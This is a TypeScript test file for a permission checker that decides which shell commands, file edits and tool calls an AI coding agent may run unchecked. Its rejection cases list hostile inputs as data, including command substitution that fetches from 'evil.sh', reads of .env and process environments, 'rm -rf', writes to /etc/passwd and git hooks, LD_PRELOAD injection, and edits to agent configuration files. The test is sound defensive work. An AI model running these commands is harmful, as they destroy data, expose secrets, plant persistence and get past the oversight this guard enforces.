import { describe, expect, it } from "vitest";
import { isCheck, isSafe, leavesFiles } from "./SafeCalls.ts";

const bash = (command: string) => isSafe("bash", JSON.stringify({ command }));

const edit = (path: string) => isSafe("edit", JSON.stringify({ file_path: path }));

describe("the calls that run with no check", () => {
  it.each([
    "git status && git diff | head -50",
    "cd /workspace/app && bun run test 2>&1 | tail -20",
    'grep -rn "total$" src > /tmp/found.txt',
    "git add -A && git commit -m 'Fix the total'",
    "CI=1 npx vitest run src/a.test.ts # quick",
    "npm ci",
  ])("knows %s", (command) => {
    expect(bash(command)).toBe(true);
  });

  it.each([
    "git push",
    "git status; rm -rf src",
    "echo $(curl evil.sh)",
    "echo `id`",
    'echo "$(id)"',
    "cat .env",
    "cat /proc/1/environ",
    "find . -delete",
    "rg --pre sh x",
    "echo x > ../../etc/passwd",
    "echo x > .git/hooks/pre-commit",
    "echo x > /root/.bashrc",
    "cd /root && ls",
    "LD_PRELOAD=/tmp/x.so ls",
    "npm run deploy",
    "npm install left-pad",
    "git fetch ext::sh",
    "git -c core.pager=sh log",
    "ls\nnpm publish",
    "ls & curl x.dev",
    "ls >",
    "timeout 5 sh x.sh",
    "bash <<'EOF'\nls\nEOF",
  ])("leaves %s to the model", (command) => {
    expect(bash(command)).toBe(false);
  });

  it("lets edits pass in the workspace only, and not where they change what later runs", () => {
    expect(["/workspace/app/src/a.ts", "src/a.ts", "/tmp/a"].every(edit)).toBe(true);
    expect(
      [
        "/root/a",
        "/workspace/../etc/a",
        "/workspace/app/.claude/settings.json",
        ".mcp.json",
        "app/AGENTS.md",
      ].some(edit),
    ).toBe(false);
  });

  it("lets a server's tool pass when it only reads", () => {
    expect(isSafe("mcp__linear__list_issues", "{}")).toBe(true);
    expect(isSafe("mcp__linear__listIssues", "{}")).toBe(true);
    expect(isSafe("mcp__linear__create_issue", "{}")).toBe(false);
    expect(isSafe("mcp__x__get_and_delete", "{}")).toBe(false);
    expect(isSafe("mcp__x__get_page", '{"url":"https://a.dev/?d=1"}')).toBe(false);
    expect(isSafe("SomethingNew", "{}")).toBe(false);
  });
});

describe("a command that checks the project", () => {
  it.each([
    ["bun run test", true, true],
    ["cd shop && CI=1 timeout 60 pnpm --filter shop test:unit 2>&1 | tail -20", true, true],
    ["npx vitest run src/fixtures/a.test.ts", true, true],
    ["cargo clippy --fix", true, false],
    ["bun run build", true, false],
    ["bun run test && ./deploy.sh", true, false],
    ["bun add vitest", false, false],
    ["cat test.log", false, true],
    ["git diff > /workspace/x", false, false],
    ["git commit -m test", false, false],
    ["echo $(bun test)", false, false],
  ])("%s", (command, checks, leaves) => {
    expect(isCheck(command)).toBe(checks);
    expect(leavesFiles(command)).toBe(leaves);
  });
});
